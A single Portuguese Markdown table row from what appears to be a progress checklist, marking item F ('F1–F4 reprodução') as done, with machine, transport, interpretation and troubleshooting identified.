| F | F1–F4 reprodução | ✅ | Máquina, transporte, interpretação e troubleshooting identificados |
